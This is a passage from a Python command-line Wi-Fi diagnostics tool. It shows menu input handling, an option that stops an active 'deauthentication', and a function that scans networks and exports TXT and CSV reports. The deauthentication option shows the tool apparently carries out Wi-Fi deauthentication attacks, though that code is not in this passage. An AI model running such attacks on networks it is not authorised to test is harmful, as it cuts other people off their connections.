                                print(f"{C.RED}Invalid selection.{C.R}")
                            time.sleep(1.5)
                        except ValueError:
                            print(f"{C.RED}Invalid input.{C.R}")
                            time.sleep(1.5)
                            
                else:
                    print(f"{C.RED}Invalid selection.{C.R}")
                    time.sleep(1.5)
            except ValueError:
                print(f"{C.RED}Invalid input.{C.R}")
                time.sleep(1.5)
                
        elif choice == "5":
            pulse("Stopping deauthentication")
            if diag.stop_deauth():
                print(f"{C.GREEN}Deauthentication stopped{C.R}")
            else:
                print(f"{C.RED}No active deauthentication to stop{C.R}")
            time.sleep(1.5)
            
        elif choice == "0":
            break
        else:
            print(f"{C.RED}Invalid option.{C.R}")
            time.sleep(0.8)

def export_menu(diag):
    clear()
    banner()
    pulse("Generating reports")
    cur = diag.current()
    nets = diag.scan()
    txt = diag.export_txt(cur, nets)
    csv = diag.export_csv(nets)
    print(f"{C.GREEN}✓ Saved:{C.R} {txt}")
    print(f"{C.GREEN}✓ Saved:{C.R} {csv}\n")
    input(f"{C.DIM}Press Enter to continue...{C.R}")
    
if __name__ == "__main__":
    main_menu()
